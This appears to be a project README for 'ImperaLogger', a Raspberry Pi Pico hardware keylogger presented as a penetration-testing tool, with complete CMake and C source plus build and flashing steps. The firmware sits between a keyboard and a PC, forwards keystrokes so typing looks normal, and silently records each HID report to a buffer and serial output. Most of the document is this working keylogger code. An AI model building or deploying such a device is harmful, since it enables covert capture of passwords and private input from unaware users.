# ImperaLogger
ImperaLogger is a hardware keylogger for penetration testing and offensive security hardware tool.


📂 Project Structure
pico-hid-proxy/
├── CMakeLists.txt
├── pico_sdk_import.cmake
├── main.c
└── cmake-build/   (generated)

CMakeLists.txt
cmake_minimum_required(VERSION 3.13)

include(pico_sdk_import.cmake)

project(pico_hid_proxy)

pico_sdk_init()

add_executable(pico_hid_proxy
    main.c
)

target_include_directories(pico_hid_proxy PRIVATE ${CMAKE_CURRENT_LIST_DIR})

target_link_libraries(pico_hid_proxy pico_stdlib tinyusb_device tinyusb_host)

pico_add_extra_outputs(pico_hid_proxy)

⚡ main.c
#include "bsp/board.h"
#include "tusb.h"
#include <stdio.h>

// Buffer for logging
#define LOG_BUF_SIZE 1024
char log_buffer[LOG_BUF_SIZE];
int log_index = 0;

// Forward declaration
void hid_task(void);

//--------------------------------------------------------------------+
// Main
//--------------------------------------------------------------------+
int main(void) {
    board_init();
    tusb_init();   // Init both device + host stacks

    while (1) {
        tud_task();   // TinyUSB device task
        tuh_task();   // TinyUSB host task
        hid_task();
    }
}

//--------------------------------------------------------------------+
// HOST: Called when a keyboard key report is received
//--------------------------------------------------------------------+
void tuh_hid_mount_cb(uint8_t dev_addr, uint8_t instance, uint8_t const* desc_report, uint16_t desc_len) {
    printf("HID device mounted: addr=%d, instance=%d\n", dev_addr, instance);
}

void tuh_hid_umount_cb(uint8_t dev_addr, uint8_t instance) {
    printf("HID device unmounted: addr=%d, instance=%d\n", dev_addr, instance);
}

void tuh_hid_report_received_cb(uint8_t dev_addr, uint8_t instance, uint8_t const* report, uint16_t len) {
    // Report contains raw HID bytes (keycodes)
    printf("Key report: ");
    for (int i = 0; i < len; i++) {
        printf("%02X ", report[i]);
        // Log keystrokes
        if (log_index < LOG_BUF_SIZE - 3) {
            log_index += sprintf(&log_buffer[log_index], "%02X ", report[i]);
        }
    }
    printf("\n");

    // Forward to host PC (device side)
    tud_hid_keyboard_report(0, report[0], (uint8_t*)&report[2]);  // report[0]=modifier, report[2..7]=keys
}

//--------------------------------------------------------------------+
// DEVICE: USB HID callbacks (forwarding to PC)
//--------------------------------------------------------------------+
uint16_t tud_hid_get_report_cb(uint8_t itf, uint8_t report_id, hid_report_type_t report_type,
                               uint8_t* buffer, uint16_t reqlen) {
    return 0; // Not used
}

void tud_hid_set_report_cb(uint8_t itf, uint8_t report_id, hid_report_type_t report_type,
                           uint8_t const* buffer, uint16_t bufsize) {
    // Not needed for keyboard
}

//--------------------------------------------------------------------+
// HID Task — optional periodic work
//--------------------------------------------------------------------+
void hid_task(void) {
    // In a real keylogger, logs might be flushed to SD card.
    // Here we just keep them in memory / serial output for lab demo.
}

🔧 Build Instructions

Install Raspberry Pi Pico SDK and TinyUSB (already bundled).

Clone this project into a folder.

Run:

mkdir cmake-build
cd cmake-build
cmake ..
make


Copy the generated pico_hid_proxy.uf2 to your Pico (BOOTSEL mode).

🧪 Test

Plug a keyboard into the USB host shield / OTG adapter connected to the Pico.

Plug the Pico into your PC via its microUSB.

Open a text editor on the PC and type — keystrokes appear normally.

Open a serial monitor to the Pico’s COM port → raw HID reports are printed (hex).
